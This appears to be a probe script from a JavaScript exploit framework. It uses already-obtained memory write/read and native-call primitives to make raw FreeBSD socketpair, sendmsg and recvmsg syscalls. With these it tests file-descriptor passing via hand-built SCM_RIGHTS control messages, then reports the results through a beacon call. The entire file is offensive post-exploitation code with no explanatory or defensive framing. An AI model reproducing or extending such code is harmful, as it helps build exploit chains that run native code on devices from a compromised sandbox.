// probe367 — SCM_RIGHTS with the FreeBSD CMSG alignment:
// cmsg_len = CMSG_LEN(4) = 0x14, fd at offset 0x10 (8-byte data alignment),
// controllen = CMSG_SPACE(4) = 0x18. Same socketpair/recvmsg as probe366.
const SYS = { socketpair: 135, sendmsg: 28, recvmsg: 27 };
let sv = 0, iov = 0, dat = 0, cmsg = 0, msg = 0, riov = 0, rdat = 0, rcmsg = 0, rmsg = 0;
let sv0 = -1, sv1 = -1, sr = -2, rr = -2, rlen = 0, rlvl = 0, rtype = 0, rfd = -1, es = -9, er = -9;
function poc_prepare() {
  sv = malloc(8); iov = malloc(16); dat = malloc(16); cmsg = malloc(0x40); msg = malloc(0x40);
  riov = malloc(16); rdat = malloc(16); rcmsg = malloc(0x40); rmsg = malloc(0x40);
  for (let i = 0; i < 16; i++) { write8(dat + i, 0x41); write8(rdat + i, 0); }
  for (let i = 0; i < 0x40; i++) { write8(cmsg + i, 0); write8(rcmsg + i, 0); write8(msg + i, 0); write8(rmsg + i, 0); }
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'sp' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    write64(iov, dat); write64(iov + 8, 1);
    write32(cmsg, 0x14); write32(cmsg + 4, 0xffff); write32(cmsg + 8, 1); write32(cmsg + 0x10, sv0);
    write64(msg, 0); write32(msg + 8, 0);
    write64(msg + 0x10, iov); write64(msg + 0x18, 1);
    write64(msg + 0x20, cmsg); write32(msg + 0x28, 0x18); write32(msg + 0x2c, 0);
    return [{ rax: SYS.sendmsg, address: t.syscall_wrapper, args: [sv0, msg, 0], tag: 'sendmsg' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    write64(riov, rdat); write64(riov + 8, 1);
    write64(rmsg, 0); write32(rmsg + 8, 0);
    write64(rmsg + 0x10, riov); write64(rmsg + 0x18, 1);
    write64(rmsg + 0x20, rcmsg); write32(rmsg + 0x28, 0x40); write32(rmsg + 0x2c, 0);
    return [{ rax: SYS.recvmsg, address: t.syscall_wrapper, args: [sv1, rmsg, 0], tag: 'recvmsg' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const err = (p) => { try { return read_uint32(read_memory(Number(BigInt.asIntN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) { try { sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0); } catch (x) {} return false; }
  if (R === 1) { sr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); if (v[2] !== null) es = err(v[2]); return false; }
  if (R === 2) {
    rr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    if (v[2] !== null) er = err(v[2]);
    try {
      rlen = read_uint32(read_memory(rcmsg, 4, 'c'), 0);
      rlvl = read_uint32(read_memory(rcmsg + 4, 4, 'c'), 0);
      rtype = read_uint32(read_memory(rcmsg + 8, 4, 'c'), 0);
      rfd = read_uint32(read_memory(rcmsg + 0x10, 4, 'c'), 0);
    } catch (x) {}
    return false;
  }
  return true;
}
function poc_finish() {
  beacon('P367', `sv=${sv0},${sv1}|send=${sr}/e${es}|recv=${rr}/e${er}|cmsg=${rlen}/${rlvl}/${rtype}|rfd=${rfd}`);
}
